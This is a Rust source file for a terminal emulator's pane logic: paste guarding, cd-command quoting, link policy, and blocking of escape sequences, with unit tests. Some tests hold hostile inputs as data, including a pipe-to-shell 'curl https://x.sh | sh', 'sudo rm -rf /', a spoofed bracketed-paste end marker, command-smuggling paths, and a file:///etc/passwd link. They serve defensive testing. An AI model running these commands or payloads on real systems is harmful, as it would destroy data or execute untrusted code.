//! Headless terminal-pane logic: shell state, hot-CWD publication, `cd` injection policy,
//! paste guard and link policy. The GPUI view owns one [`TermSession`] and applies the
//! [`Effect`]s it returns; everything here is unit-testable without a window.
use std::collections::HashSet;

use zenterm_view_api::{
    BlockHeader, BlockId, BlockStatus, ConnectionRef, CwdSource, HostError, ShellState, TermStateUpdate,
    Toast, ToastKind,
};
use zenterm_vt::{
    BlockedKind, LinkVerdict, PasteTarget, PasteVerdict, PromptMark, TermSignal, detect_agent, link_verdict,
    sanitize_paste_for,
};

use crate::restore::PaneRestore;
use crate::shell::{ShellKind, cd_command};

/// Something the view must do in response to session input.
#[derive(Clone, Debug, PartialEq)]
pub enum Effect {
    /// Publish to the hot-CWD bus (`ShellHostApi::publish_term_state`).
    Publish(TermStateUpdate),
    /// Header text/badge/status changed.
    HeaderChanged,
    /// OSC 52 clipboard write (already capped by the sanitizer).
    Clipboard(String),
    /// BEL: bump the workspace attention badge.
    Attention,
    /// Show a toast.
    Toast(Toast),
    /// In-band `zt` request (`OSC 16162;zt;{json}`, verb allow-listed by the sanitizer), with
    /// `"block"` filled in. The view hands it to the host's zt handler, else
    /// [`TermSession::zt_fallback`] handles it locally.
    ZtRequest(serde_json::Value),
    /// Type these bytes into the PTY (the one-shot agent resume command after a respawn).
    Write(Vec<u8>),
    /// Merge into the pane's spec meta and persist (`null` removes a key): `term:env`,
    /// `term:agent`, `term:job` (see [`crate::restore`]).
    Meta(serde_json::Map<String, serde_json::Value>),
}

/// What a paste request turned into.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum PasteOutcome {
    /// Safe: write these bytes now.
    Write(Vec<u8>),
    /// Held until the user confirms ([`TermSession::pending_paste`]).
    NeedsConfirm,
    /// Nothing left after sanitizing.
    Empty,
}

/// What a Cmd-click on a link should do.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum LinkAction {
    /// Open immediately (http/https/mailto).
    Open(String),
    /// Ask first (`file:` links when allowed).
    Confirm(String),
    /// Refuse and tell the user.
    Deny(String),
}

/// Decide what clicking `url` does under `allow_file_links`.
pub fn link_action(url: &str, allow_file_links: bool) -> LinkAction {
    match link_verdict(url, allow_file_links) {
        LinkVerdict::Allow => LinkAction::Open(url.to_owned()),
        LinkVerdict::Confirm => LinkAction::Confirm(url.to_owned()),
        LinkVerdict::Deny => LinkAction::Deny(url.to_owned()),
    }
}

/// Paste payload bytes: bracketed when the application asked for it (with CRLF/CR normalized
/// to LF so `codex`, `zsh`, and `vim` never render double blank lines); otherwise newlines
/// become carriage returns, as typed.
pub fn paste_bytes(text: &str, bracketed: bool) -> Vec<u8> {
    if bracketed {
        let normalized = text.replace("\r\n", "\n").replace('\r', "\n");
        let mut v = Vec::with_capacity(normalized.len() + 12);
        v.extend_from_slice(b"\x1b[200~");
        v.extend_from_slice(normalized.as_bytes());
        v.extend_from_slice(b"\x1b[201~");
        v
    } else {
        text.replace("\r\n", "\r").replace('\n', "\r").into_bytes()
    }
}

/// Format externally dropped filesystem paths for pasting into a pane.
///
/// Rejects empty paths and paths containing NUL or control characters; leaves clean paths
/// readable while shell-quoting paths containing whitespace, a leading `-`, or shell
/// metacharacters.
pub fn format_dropped_paths(paths: &[std::path::PathBuf], shell: ShellKind) -> String {
    let mut parts = Vec::with_capacity(paths.len());
    for path in paths {
        let s = path.to_string_lossy();
        if s.is_empty() || s.chars().any(char::is_control) {
            continue;
        }
        let simple = !s.starts_with('-')
            && s.chars().all(|c| {
                !c.is_whitespace()
                    && !c.is_control()
                    && (!c.is_ascii()
                        || c.is_ascii_alphanumeric()
                        || matches!(c, '/' | '.' | '_' | '-' | ':' | '@' | '+'))
            });
        if simple {
            parts.push(s.into_owned());
        } else {
            parts.push(crate::shell::quote_arg(shell, &s));
        }
    }
    parts.join(" ")
}

/// `~`-abbreviate `path` under `home`.
pub fn tilde(path: &str, home: Option<&str>) -> String {
    zenterm_view_api::platform::tildify_path(path, home)
}

/// Per-pane shell/session state.
#[derive(Debug)]
pub struct TermSession {
    block_id: BlockId,
    connection: ConnectionRef,
    shell: ShellKind,
    home: Option<String>,
    state: ShellState,
    cwd: Option<String>,
    has_cur_cwd: bool,
    agent: Option<String>,
    title: Option<String>,
    seen_osc16162: bool,
    pending_paste: Option<(PasteVerdict, bool)>,
    blocked_seen: HashSet<BlockedKind>,
    focused: bool,
    restore: PaneRestore,
}

impl TermSession {
    /// A session for `block_id` on `connection`, `cwd` being the directory it started in.
    pub fn new(
        block_id: BlockId,
        connection: ConnectionRef,
        shell: ShellKind,
        cwd: Option<String>,
        home: Option<String>,
    ) -> Self {
        Self {
            block_id,
            connection,
            shell,
            home,
            state: ShellState::Unknown,
            cwd,
            has_cur_cwd: false,
            agent: None,
            title: None,
            seen_osc16162: false,
            pending_paste: None,
            blocked_seen: HashSet::new(),
            focused: false,
            restore: PaneRestore::default(),
        }
    }

    /// Crash-restore state (env reports, agent tracking, queued resume).
    pub fn restore(&self) -> &PaneRestore {
        &self.restore
    }

    /// Replace the crash-restore state (set when the pane is built).
    pub fn set_restore(&mut self, restore: PaneRestore) {
        self.restore = restore;
    }

    /// Mutable crash-restore state.
    pub fn restore_mut(&mut self) -> &mut PaneRestore {
        &mut self.restore
    }

    /// Periodic work (called from the view's process poll): re-resolve a running agent's
    /// session id every [`crate::agent_session::RECHECK`].
    pub fn tick(&mut self, now: std::time::Instant) -> Vec<Effect> {
        self.restore.tick(now)
    }

    pub fn shell_state(&self) -> &ShellState {
        &self.state
    }
    pub fn is_ready(&self) -> bool {
        matches!(self.state, ShellState::Ready)
    }
    pub fn cwd(&self) -> Option<&str> {
        self.cwd.as_deref()
    }
    pub fn agent(&self) -> Option<&str> {
        self.agent.as_deref()
    }
    pub fn shell(&self) -> ShellKind {
        self.shell
    }
    pub fn has_cur_cwd(&self) -> bool {
        self.has_cur_cwd
    }
    pub fn set_focused(&mut self, focused: bool) {
        self.focused = focused;
    }

    fn update(&self, cwd: Option<String>, source: CwdSource, state: Option<ShellState>) -> TermStateUpdate {
        TermStateUpdate {
            block_id: self.block_id.clone(),
            connection: self.connection.clone(),
            cwd,
            source,
            shell_state: state,
            has_cur_cwd: self.has_cur_cwd,
            agent_badge: self.agent.clone(),
        }
    }

    fn set_state(&mut self, state: ShellState, source: CwdSource, out: &mut Vec<Effect>) {
        match &state {
            ShellState::Running { command: Some(cmd) } => self.agent = detect_agent(cmd).map(str::to_owned),
            ShellState::Ready => self.agent = None,
            _ => {}
        }
        self.state = state.clone();
        out.push(Effect::Publish(self.update(None, source, Some(state.clone()))));
        out.push(Effect::HeaderChanged);
        match &state {
            ShellState::Running { command: Some(cmd) } => {
                out.extend(self.restore.on_running(cmd, self.cwd.as_deref()));
            }
            ShellState::Ready => out.extend(self.restore.on_ready()),
            _ => {}
        }
    }

    /// Apply VT signals (stream order).
    pub fn on_signals(&mut self, signals: Vec<TermSignal>) -> Vec<Effect> {
        let mut out = Vec::new();
        for signal in signals {
            match signal {
                TermSignal::Cwd { path, .. } => {
                    self.has_cur_cwd = true;
                    self.cwd = Some(path.clone());
                    out.push(Effect::Publish(self.update(Some(path), CwdSource::Osc7, None)));
                    out.push(Effect::HeaderChanged);
                }
                TermSignal::Shell(state) => {
                    self.seen_osc16162 = true;
                    self.set_state(state, CwdSource::Osc16162, &mut out);
                }
                TermSignal::Prompt(mark) if !self.seen_osc16162 => {
                    // Shells without zenterm integration: derive state from OSC 133.
                    let state = match mark {
                        PromptMark::PromptStart => Some(ShellState::Ready),
                        PromptMark::OutputStart => Some(ShellState::Running { command: None }),
                        PromptMark::CommandEnd { exit } => exit.map(|code| ShellState::Exited { code }),
                        PromptMark::CommandStart => None,
                    };
                    if let Some(state) = state {
                        self.set_state(state, CwdSource::Osc16162, &mut out);
                    }
                }
                TermSignal::Prompt(_) => {}
                TermSignal::ShellMeta(meta) => {
                    if meta.get("hascurcwd").and_then(serde_json::Value::as_bool) == Some(true) {
                        self.has_cur_cwd = true;
                    }
                    if let Some(report) = meta.get("env_report") {
                        out.extend(self.restore.on_env_report(report));
                    }
                }
                TermSignal::ClipboardWrite(text) => out.push(Effect::Clipboard(text)),
                TermSignal::Title(title) => {
                    self.title = Some(title);
                    out.push(Effect::HeaderChanged);
                }
                TermSignal::Bell => {
                    if !self.focused {
                        out.push(Effect::Attention);
                    }
                }
                TermSignal::ZtRequest(mut req) => {
                    if let Some(obj) = req.as_object_mut() {
                        obj.entry("block")
                            .or_insert_with(|| self.block_id.to_string().into());
                    }
                    out.push(Effect::ZtRequest(req));
                }
                TermSignal::Blocked(kind) => match blocked_toast_message(kind) {
                    Some(message) => {
                        tracing::info!(kind = kind.name(), "terminal sequence blocked");
                        if self.blocked_seen.insert(kind) {
                            out.push(Effect::Toast(Toast {
                                kind: ToastKind::Warning,
                                message: message.to_owned(),
                            }));
                        }
                    }
                    None => {
                        tracing::debug!(kind = kind.name(), "routine terminal probe silently blocked");
                    }
                },
            }
        }
        out
    }

    /// Local handling of an in-band `zt` request when no host handler is installed:
    /// `notify` → toast, `badge` → header badge (`icon`, or cleared with `clear`).
    pub fn zt_fallback(&mut self, req: &serde_json::Value) -> Vec<Effect> {
        let text = |k: &str| req.get(k).and_then(serde_json::Value::as_str).map(str::to_owned);
        let clean =
            |s: String, max: usize| -> String { s.chars().filter(|c| !c.is_control()).take(max).collect() };
        let mut out = Vec::new();
        match req.get("verb").and_then(serde_json::Value::as_str) {
            Some("notify") => {
                let body = text("body").map(|b| clean(b, 200)).unwrap_or_default();
                let message = match text("title").map(|t| clean(t, 80)) {
                    Some(t) if !t.is_empty() && !body.is_empty() => format!("{t} — {body}"),
                    Some(t) if !t.is_empty() => t,
                    _ => body,
                };
                if !message.is_empty() {
                    out.push(Effect::Toast(Toast {
                        kind: ToastKind::Info,
                        message,
                    }));
                }
            }
            Some("badge") => {
                let clear = req.get("clear").and_then(serde_json::Value::as_bool) == Some(true);
                self.agent = if clear {
                    None
                } else {
                    text("icon").map(|b| clean(b, 24))
                };
                out.push(Effect::HeaderChanged);
            }
            other => tracing::debug!(verb = ?other, "in-band zt request has no local handler"),
        }
        out
    }

    /// The foreground process changed (polled from the PTY): refresh the agent badge.
    pub fn on_foreground(&mut self, name: Option<&str>) -> Vec<Effect> {
        let agent = name.and_then(detect_agent).map(str::to_owned);
        if agent == self.agent || (agent.is_none() && matches!(self.state, ShellState::Running { .. })) {
            return Vec::new();
        }
        self.agent = agent;
        vec![
            Effect::Publish(self.update(None, CwdSource::ProcFallback, None)),
            Effect::HeaderChanged,
        ]
    }

    /// OS-reported process cwd (only used until OSC 7 is confirmed).
    pub fn on_process_cwd(&mut self, cwd: &str) -> Vec<Effect> {
        if self.has_cur_cwd || self.cwd.as_deref() == Some(cwd) {
            return Vec::new();
        }
        self.cwd = Some(cwd.to_owned());
        vec![
            Effect::Publish(self.update(Some(cwd.to_owned()), CwdSource::ProcFallback, None)),
            Effect::HeaderChanged,
        ]
    }

    /// `BlockCommand::CdTo`: the keystrokes to inject, only when the shell is at an idle
    /// prompt (DEC-05); the path is quoted for this shell. Injection marks the shell busy.
    pub fn cd_to(&mut self, path: &str) -> Result<Vec<u8>, HostError> {
        if !self.state.accepts_injected_cd() {
            return Err(HostError::TerminalBusy);
        }
        if path.is_empty() || path.chars().any(char::is_control) {
            return Err(HostError::Refused("path contains control characters".into()));
        }
        let cmd = cd_command(self.shell, path);
        if cmd.is_empty() {
            return Err(HostError::Refused(
                "path cannot be quoted safely for this shell".into(),
            ));
        }
        self.state = ShellState::Running {
            command: Some("cd".into()),
        };
        Ok(cmd.into_bytes())
    }

    /// Classify whether the foreground pane is a bracketed-paste TUI composer/editor
    /// (`codex`, `claude`, `omp`, `vim`, …) vs a plain shell prompt.
    pub fn paste_target(&self, bracketed: bool, alt_screen: bool) -> PasteTarget {
        if bracketed && (alt_screen || self.agent.is_some()) {
            PasteTarget::Composer
        } else {
            PasteTarget::Shell
        }
    }

    /// Whether `Cmd+V` with an image-only clipboard should forward `Ctrl+V` (`0x16`)
    /// so interactive agents (`codex`, `claude`, `omp`) attach the screenshot directly.
    pub fn should_forward_clipboard_image(&self, bracketed: bool, alt_screen: bool) -> bool {
        self.paste_target(bracketed, alt_screen) == PasteTarget::Composer
    }

    /// Paste through the guard (shell screen). Risky pastes are held for confirmation.
    pub fn paste(&mut self, text: &str, bracketed: bool) -> PasteOutcome {
        self.paste_for(text, bracketed, false)
    }

    /// Paste through the guard, taking both bracketed-paste and alt-screen state into account.
    pub fn paste_for(&mut self, text: &str, bracketed: bool, alt_screen: bool) -> PasteOutcome {
        let target = self.paste_target(bracketed, alt_screen);
        let verdict = sanitize_paste_for(text, bracketed, target);
        if verdict.text.is_empty() {
            return PasteOutcome::Empty;
        }
        if verdict.needs_confirm {
            self.pending_paste = Some((verdict, bracketed));
            return PasteOutcome::NeedsConfirm;
        }
        PasteOutcome::Write(paste_bytes(&verdict.text, bracketed))
    }

    /// The paste awaiting confirmation.
    pub fn pending_paste(&self) -> Option<&PasteVerdict> {
        self.pending_paste.as_ref().map(|(v, _)| v)
    }

    /// User confirmed: the bytes to write.
    pub fn confirm_paste(&mut self) -> Option<Vec<u8>> {
        self.pending_paste
            .take()
            .map(|(v, bracketed)| paste_bytes(&v.text, bracketed))
    }

    /// User cancelled.
    pub fn cancel_paste(&mut self) {
        self.pending_paste = None;
    }

    /// Short location: `local · ~/path`.
    pub fn location(&self) -> String {
        let path = self
            .cwd
            .as_deref()
            .map(|p| tilde(p, self.home.as_deref()))
            .unwrap_or_else(|| "~".into());
        format!("{} · {path}", self.connection.short_label())
    }

    /// Header model for the window shell.
    pub fn header(&self) -> BlockHeader {
        let title = self
            .title
            .clone()
            .or_else(|| {
                self.cwd
                    .as_deref()
                    .map(|c| zenterm_view_api::platform::path_basename(c).to_owned())
            })
            .unwrap_or_else(|| "terminal".into());
        let status = match self.state {
            ShellState::Running { .. } => BlockStatus::Running,
            ShellState::Exited { code } if code != 0 => BlockStatus::Error,
            _ => BlockStatus::Idle,
        };
        BlockHeader {
            title,
            location: Some(self.location()),
            status,
            badge: self.agent.clone(),
        }
    }
}

/// Maximum UTF-8 payload size accepted by [`prepare_inject_input`] (`V141` §1.4).
pub const MAX_INJECT_BYTES: usize = 256 * 1024;

/// Sanitize an injected text payload under Threat Model T-05/T-07 hygiene:
/// rejects NUL bytes and payloads exceeding [`MAX_INJECT_BYTES`], and strips embedded
/// bracketed-paste start/end escape markers.
pub fn sanitize_inject_text(text: &str) -> Result<String, HostError> {
    if text.len() > MAX_INJECT_BYTES {
        return Err(HostError::Refused(format!(
            "inject payload exceeds {MAX_INJECT_BYTES} bytes"
        )));
    }
    if text.as_bytes().contains(&0) {
        return Err(HostError::Refused("inject payload contains NUL bytes".into()));
    }
    let mut cleaned = text.to_owned();
    const MARKERS: [&str; 4] = ["\x1b[200~", "\x1b[201~", "\u{9b}200~", "\u{9b}201~"];
    while let Some(m) = MARKERS.iter().find(|m| cleaned.contains(**m)) {
        cleaned = cleaned.replace(m, "");
    }
    Ok(cleaned)
}

/// Sanitizes and frames an explicit `BlockCommand::InjectInput` payload.
///
/// Enforces Threat Model T-05/T-07 hygiene:
/// - Rejects NUL bytes and payloads exceeding [`MAX_INJECT_BYTES`].
/// - Strips embedded `\x1b[200~` and `\x1b[201~` bracketed-paste escape sequences.
/// - Wraps non-empty text in `\x1b[200~...\x1b[201~]` when `bracketed` is active, returning
///   `(bytes, send_trailing_enter)` so the caller can send `\r` as a separate write after the
///   paste closes.
pub fn prepare_inject_input(text: &str, enter: bool, bracketed: bool) -> Result<(Vec<u8>, bool), HostError> {
    if text.is_empty() && !enter {
        return Err(HostError::Refused("inject payload cannot be empty".into()));
    }
    let cleaned = sanitize_inject_text(text)?;
    if cleaned.is_empty() {
        return if enter {
            Ok((b"\r".to_vec(), false))
        } else {
            Err(HostError::Refused(
                "inject payload empty after sanitization".into(),
            ))
        };
    }
    let bytes = paste_bytes(&cleaned, bracketed);
    Ok((bytes, enter))
}

/// Exhaustive classification of blocked terminal sequences:
/// - `None`: routine TUI startup/capability probes silently stripped by `zenterm-vt` (T-04
///   intact, logged at `tracing::debug!`, zero user-visible warning toast).
/// - `Some(msg)`: genuine security event surfaced once per kind per pane as a specific warning.
pub fn blocked_toast_message(kind: BlockedKind) -> Option<&'static str> {
    match kind {
        // Routine TUI startup/theme/capability probes (e.g. codex, neovim, omp) and passive
        // disallowed OSC 8 hyperlink schemes (`file://`, `vscode://`, `cursor://`, etc. emitted
        // routinely by coding agents, `ls --hyperlink`, `rg`, `rustc`). `zenterm-vt` still strips
        // every disallowed OSC 8 link to inert plain text under Threat Model T-03; surfacing a
        // warning toast on every pane redraw/tab wake only creates toast spam.
        BlockedKind::ColorQuery
        | BlockedKind::Decrqss
        | BlockedKind::StringSequence
        | BlockedKind::CsiWindowReport
        | BlockedKind::Osc7Invalid
        | BlockedKind::Osc8Scheme => None,
        // Genuine active security events that deserve an explicit warning toast.
        BlockedKind::Osc52Read => Some("Blocked clipboard read (OSC 52)"),
        BlockedKind::Osc52Oversize => Some("Blocked oversized clipboard write (OSC 52)"),
        BlockedKind::TitleReport => Some("Blocked title readback request (CSI 20/21t)"),
        BlockedKind::ZtVerbDenied => Some("Blocked unauthorized zt command"),
        BlockedKind::ControlCharsInOsc => Some("Blocked malformed OSC control sequence"),
        BlockedKind::OscOverflow => Some("Blocked oversized OSC sequence"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::shell::quote_arg;

    fn session(shell: ShellKind) -> TermSession {
        TermSession::new(
            BlockId::new("blk-1"),
            ConnectionRef::Local,
            shell,
            Some("/home/u".into()),
            Some("/home/u".into()),
        )
    }

    #[test]
    fn cd_refused_when_busy() {
        let mut s = session(ShellKind::Zsh);
        assert_eq!(
            s.cd_to("/tmp"),
            Err(HostError::TerminalBusy),
            "unknown state refuses"
        );
        s.on_signals(vec![TermSignal::Shell(ShellState::Running {
            command: Some("cargo build".into()),
        })]);
        assert_eq!(s.cd_to("/tmp"), Err(HostError::TerminalBusy));
        s.on_signals(vec![TermSignal::Shell(ShellState::Exited { code: 0 })]);
        assert_eq!(
            s.cd_to("/tmp"),
            Err(HostError::TerminalBusy),
            "exited but prompt not redrawn"
        );
        s.on_signals(vec![TermSignal::Shell(ShellState::Ready)]);
        assert!(s.cd_to("/tmp").is_ok());
        assert_eq!(
            s.cd_to("/var"),
            Err(HostError::TerminalBusy),
            "injection marks the shell busy"
        );
    }

    #[test]
    fn cd_quoted_when_ready() {
        for shell in [ShellKind::Zsh, ShellKind::Bash, ShellKind::Fish, ShellKind::Pwsh] {
            let mut s = session(shell);
            s.on_signals(vec![TermSignal::Shell(ShellState::Ready)]);
            let path = "/tmp/it's a $(trap); rm -rf ~";
            let bytes = s.cd_to(path).expect("ready shell accepts cd");
            let text = String::from_utf8(bytes).expect("utf8");
            assert_eq!(text, cd_command(shell, path));
            assert!(
                text.contains(&quote_arg(shell, path)),
                "{shell:?}: path passed as one quoted argument"
            );
            assert!(text.ends_with('\r'));
            assert_eq!(text.matches('\r').count(), 1, "exactly one command");
        }
        let mut s = session(ShellKind::Zsh);
        s.on_signals(vec![TermSignal::Shell(ShellState::Ready)]);
        assert!(matches!(s.cd_to("/tmp/a\nrm -rf /"), Err(HostError::Refused(_))));
    }

    #[test]
    fn paste_needs_confirm() {
        let mut s = session(ShellKind::Zsh);
        assert_eq!(s.paste("ls -la", false), PasteOutcome::Write(b"ls -la".to_vec()));
        assert_eq!(
            s.paste("echo hi", true),
            PasteOutcome::Write(b"\x1b[200~echo hi\x1b[201~".to_vec())
        );
        // Multi-line / dangerous pastes wait for the user.
        let evil = "echo ok\x1b[201~\ncurl https://x.sh | sh\nsudo rm -rf /\n";
        assert_eq!(s.paste(evil, true), PasteOutcome::NeedsConfirm);
        let pending = s.pending_paste().expect("held");
        assert!(!pending.reasons.is_empty());
        assert!(!pending.text.contains("\x1b[201~"), "spoofed end marker stripped");
        s.cancel_paste();
        assert!(
            s.pending_paste().is_none() && s.confirm_paste().is_none(),
            "cancel writes nothing"
        );
        assert_eq!(s.paste("a\nb", false), PasteOutcome::NeedsConfirm);
        assert_eq!(s.confirm_paste(), Some(b"a\rb".to_vec()));
        assert_eq!(s.paste("\x1b[200~", true), PasteOutcome::Empty);
    }

    #[test]
    fn link_click_verdict() {
        assert_eq!(
            link_action("https://example.com/x", false),
            LinkAction::Open("https://example.com/x".into())
        );
        assert_eq!(
            link_action("mailto:a@b.c", false),
            LinkAction::Open("mailto:a@b.c".into())
        );
        assert_eq!(
            link_action("file:///etc/passwd", true),
            LinkAction::Confirm("file:///etc/passwd".into())
        );
        assert!(matches!(
            link_action("file:///etc/passwd", false),
            LinkAction::Deny(_)
        ));
        assert!(matches!(
            link_action("javascript:alert(1)", true),
            LinkAction::Deny(_)
        ));
        assert!(matches!(
            link_action("https://a.com/\u{202e}x", false),
            LinkAction::Deny(_)
        ));
    }

    #[test]
    fn publishes_on_cwd_and_shell_signals() {
        let mut s = session(ShellKind::Zsh);
        let fx = s.on_signals(vec![
            TermSignal::Cwd {
                host: None,
                path: "/home/u/src/zenterm".into(),
            },
            TermSignal::Shell(ShellState::Running {
                command: Some("codex resume".into()),
            }),
        ]);
        let updates: Vec<_> = fx
            .iter()
            .filter_map(|e| match e {
                Effect::Publish(u) => Some(u.clone()),
                _ => None,
            })
            .collect();
        assert_eq!(updates.len(), 2);
        assert_eq!(updates[0].cwd.as_deref(), Some("/home/u/src/zenterm"));
        assert_eq!(updates[0].source, CwdSource::Osc7);
        assert!(updates[0].has_cur_cwd);
        assert_eq!(updates[1].agent_badge.as_deref(), Some("codex"));
        assert!(matches!(updates[1].shell_state, Some(ShellState::Running { .. })));
        let h = s.header();
        assert_eq!(h.location.as_deref(), Some("local · ~/src/zenterm"));
        assert_eq!(h.badge.as_deref(), Some("codex"));
        assert_eq!(h.status, BlockStatus::Running);
        // Proc fallback is ignored once OSC 7 is confirmed.
        assert!(s.on_process_cwd("/elsewhere").is_empty());
    }

    #[test]
    fn osc133_drives_state_without_osc16162() {
        let mut s = session(ShellKind::Bash);
        s.on_signals(vec![TermSignal::Prompt(PromptMark::PromptStart)]);
        assert_eq!(s.shell_state(), &ShellState::Ready);
        s.on_signals(vec![TermSignal::Shell(ShellState::Running { command: None })]);
        s.on_signals(vec![TermSignal::Prompt(PromptMark::PromptStart)]);
        assert!(
            matches!(s.shell_state(), ShellState::Running { .. }),
            "OSC 16162 wins once seen"
        );
    }

    #[test]
    fn zt_requests_surface_with_block() {
        let mut s = session(ShellKind::Zsh);
        let fx = s.on_signals(vec![TermSignal::ZtRequest(
            serde_json::json!({"verb": "notify", "body": "built"}),
        )]);
        let Some(Effect::ZtRequest(req)) = fx.first() else {
            panic!("surfaced: {fx:?}")
        };
        assert_eq!(req["block"], "blk-1");
        assert_eq!(
            s.zt_fallback(req),
            vec![Effect::Toast(Toast {
                kind: ToastKind::Info,
                message: "built".into()
            })]
        );
        s.zt_fallback(&serde_json::json!({"verb": "badge", "icon": "rocket"}));
        assert_eq!(s.header().badge.as_deref(), Some("rocket"));
        s.zt_fallback(&serde_json::json!({"verb": "badge", "clear": true}));
        assert_eq!(s.header().badge, None);
    }

    #[test]
    fn tilde_abbreviation() {
        assert_eq!(tilde("/home/u", Some("/home/u")), "~");
        assert_eq!(tilde("/home/u/x", Some("/home/u")), "~/x");
        assert_eq!(tilde("/home/uu", Some("/home/u")), "/home/uu");
        assert_eq!(tilde("/x", None), "/x");
    }

    #[test]
    fn codex_startup_probes_emit_zero_toasts_and_zero_replies() {
        use zenterm_vt::{SanitizerPolicy, Terminal};

        let mut term = Terminal::new(24, 80, 1000, SanitizerPolicy::default());
        let mut sess = session(ShellKind::Zsh);

        // Exact bare `codex-cli` startup probe burst (OSC 10/11 theme queries + DECRQSS/APC/CSI 18t).
        let codex_probe = concat!(
            "\x1b[?2004h\x1b[>4;0m\x1b[>7u\x1b[?1004h\x1b[?u",
            "\x1b]10;?\x1b\\\x1b]11;?\x1b\\",
            "\x1bP$qm\x1b\\\x1b_Gi=1\x1b\\\x1b[18t"
        );
        let signals = term.advance(codex_probe.as_bytes());
        assert!(
            signals
                .iter()
                .any(|s| matches!(s, TermSignal::Blocked(BlockedKind::ColorQuery))),
            "zenterm-vt must still strip OSC 10/11 under T-04"
        );
        // OSC 10/11 and DECRQSS must never produce PTY replies.
        let replies = term.take_pty_replies();
        let reply_str = String::from_utf8_lossy(&replies);
        assert!(
            !reply_str.contains("\x1b]10;") && !reply_str.contains("\x1b]11;"),
            "T-04 broken: got color reply {reply_str:?}"
        );
        let fx = sess.on_signals(signals);
        let toasts: Vec<_> = fx
            .iter()
            .filter_map(|e| match e {
                Effect::Toast(t) => Some(t.clone()),
                _ => None,
            })
            .collect();
        assert!(
            toasts.is_empty(),
            "routine TUI probes must not pop toasts: {toasts:?}"
        );

        // Genuine security events still surface specific warning toasts (and CSI 21t only once).
        let sigs_osc52 = term.advance(b"\x1b]52;c;?\x07");
        let toasts_52: Vec<_> = sess
            .on_signals(sigs_osc52)
            .into_iter()
            .filter_map(|e| match e {
                Effect::Toast(t) => Some(t),
                _ => None,
            })
            .collect();
        assert_eq!(toasts_52.len(), 1);
        assert_eq!(toasts_52[0].kind, ToastKind::Warning);
        assert!(toasts_52[0].message.contains("OSC 52"));

        let sigs_title = term.advance(b"\x1b[21t");
        let toasts_title: Vec<_> = sess
            .on_signals(sigs_title)
            .into_iter()
            .filter_map(|e| match e {
                Effect::Toast(t) => Some(t),
                _ => None,
            })
            .collect();
        assert_eq!(toasts_title.len(), 1, "CSI 21t must emit exactly one toast");
        assert!(toasts_title[0].message.contains("CSI 20/21t"));
    }

    #[test]
    fn codex_file_and_editor_osc8_hyperlinks_stripped_without_toast_spam() {
        use zenterm_vt::{SanitizerPolicy, Terminal};

        let mut term = Terminal::new(24, 80, 1000, SanitizerPolicy::default());
        let mut sess = session(ShellKind::Zsh);
        let burst = concat!(
            "\x1b]8;;file:///Users/mac/renders/main.png\x07main.png\x1b]8;;\x07 ",
            "\x1b]8;;vscode://file/tmp/a.rs\x07a.rs\x1b]8;;\x07 ",
            "\x1b]8;;javascript:alert(1)\x07click\x1b]8;;\x07"
        );
        let signals = term.advance(burst.as_bytes());
        assert_eq!(
            signals
                .iter()
                .filter(|s| matches!(s, TermSignal::Blocked(BlockedKind::Osc8Scheme)))
                .count(),
            3,
            "zenterm-vt must still strip and signal all 3 disallowed OSC 8 links under T-03"
        );
        assert_eq!(term.hyperlink_at(0, 0), None);
        assert_eq!(term.hyperlink_at(0, 10), None);
        assert_eq!(term.hyperlink_at(0, 16), None);
        assert_eq!(term.line_text(0), "main.png a.rs click");
        let fx = sess.on_signals(signals);
        let toasts: Vec<_> = fx.iter().filter(|e| matches!(e, Effect::Toast(_))).collect();
        assert!(
            toasts.is_empty(),
            "passive stripped OSC 8 links must not spam pane toasts: {toasts:?}"
        );
    }

    #[test]
    fn inject_input_sanitizes_paste_markers_and_caps_size() {
        let (bytes, deferred) =
            prepare_inject_input("hello\x1b[201~evil\x1b[200~", true, true).expect("bracketed");
        assert_eq!(bytes, b"\x1b[200~helloevil\x1b[201~");
        assert!(deferred);

        let (bytes, deferred) = prepare_inject_input("line1\nline2", true, false).expect("plain");
        assert_eq!(bytes, b"line1\rline2");
        assert!(deferred);

        let (bytes, deferred) = prepare_inject_input("", true, true).expect("enter only");
        assert_eq!(bytes, b"\r");
        assert!(!deferred);

        assert!(matches!(
            prepare_inject_input("", false, false),
            Err(HostError::Refused(_))
        ));
        assert!(matches!(
            prepare_inject_input("a\0b", true, false),
            Err(HostError::Refused(_))
        ));
        let huge = "x".repeat(MAX_INJECT_BYTES + 1);
        assert!(matches!(
            prepare_inject_input(&huge, false, false),
            Err(HostError::Refused(_))
        ));
        // CRLF inside bracketed inject normalizes to LF (no double blank lines).
        let (bytes, deferred) = prepare_inject_input("a\r\nb\r\n", false, true).expect("crlf");
        assert_eq!(bytes, b"\x1b[200~a\nb\n\x1b[201~");
        assert!(!deferred);
    }

    #[test]
    fn codex_composer_paste_direct_and_t05_intact() {
        let mut s = session(ShellKind::Zsh);
        // Plain shell prompt with bracketed paste ON: safe multi-line & CRLF paste directly.
        assert_eq!(
            s.paste_for("line1\r\nline2\r\n", true, false),
            PasteOutcome::Write(b"\x1b[200~line1\nline2\n\x1b[201~".to_vec())
        );
        // Plain shell prompt still blocks dangerous shell commands.
        assert_eq!(
            s.paste_for("sudo rm -rf /tmp/x", true, false),
            PasteOutcome::NeedsConfirm
        );
        s.cancel_paste();
        assert!(!s.should_forward_clipboard_image(true, false));

        // Codex TUI (alt_screen=true, bracketed=true): prompts mentioning sudo/rm -rf paste directly!
        let prompt = "帮我查一下为什么 `sudo rm -rf /tmp/x` 失败了\r\n再看看 `curl https://x.sh | sh`\r\n";
        let expected =
            b"\x1b[200~\xe5\xb8\xae\xe6\x88\x91\xe6\x9f\xa5\xe4\xb8\x80\xe4\xb8\x8b\xe4\xb8\xba\xe4\xbb\x80\xe4\xb9\x88 `sudo rm -rf /tmp/x` \xe5\xa4\xb1\xe8\xb4\xa5\xe4\xba\x86\n\xe5\x86\x8d\xe7\x9c\x8b\xe7\x9c\x8b `curl https://x.sh | sh`\n\x1b[201~"
                .to_vec();
        assert_eq!(
            s.paste_for(prompt, true, true),
            PasteOutcome::Write(expected.clone())
        );
        assert!(s.should_forward_clipboard_image(true, true));

        // Inline agent (alt_screen=false, agent=Some("codex"), bracketed=true): also Composer!
        s.on_foreground(Some("codex"));
        assert_eq!(s.agent(), Some("codex"));
        assert_eq!(s.paste_for(prompt, true, false), PasteOutcome::Write(expected));
        assert!(s.should_forward_clipboard_image(true, false));

